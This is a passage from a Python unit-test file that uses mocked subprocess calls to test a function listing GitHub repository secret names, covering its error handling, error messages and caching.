            with self.assertRaises(providers.RotorError):
                engine.github_secret_names()
        self.assertFalse(os.path.exists(self.cache))

    def test_a_failing_secret_list_names_the_repo_and_is_not_cached(self):
        repos = json.dumps([{"nameWithOwner": "o/good"}, {"nameWithOwner": "o/bad"}])
        secrets = {"o/good": json.dumps([{"name": "KEY_A"}]), "o/bad": None}
        with mock.patch.object(engine.subprocess, "run", self.gh(repos, secrets)):
            with self.assertRaises(providers.RotorError) as e:
                engine.github_secret_names()
        self.assertIn("o/bad", str(e.exception))
        self.assertNotIn("o/good", str(e.exception))
        self.assertFalse(os.path.exists(self.cache))

    def test_a_missing_gh_binary_is_a_rotor_error(self):
        with mock.patch.object(engine.subprocess, "run", side_effect=FileNotFoundError):
            with self.assertRaises(providers.RotorError):
                engine.github_secret_names()

    def test_a_complete_listing_is_returned_and_cached(self):
        repos = json.dumps([{"nameWithOwner": "o/a"}, {"nameWithOwner": "o/b"}])
        secrets = {"o/a": json.dumps([{"name": "KEY_A"}]), "o/b": "[]"}
        with mock.patch.object(engine.subprocess, "run", self.gh(repos, secrets)):
            self.assertEqual(engine.github_secret_names(), {"o/a": ["KEY_A"]})
        with mock.patch.object(engine.subprocess, "run", side_effect=AssertionError("cache should be used")):
            self.assertEqual(engine.github_secret_names(), {"o/a": ["KEY_A"]})


if __name__ == "__main__":
    unittest.main()
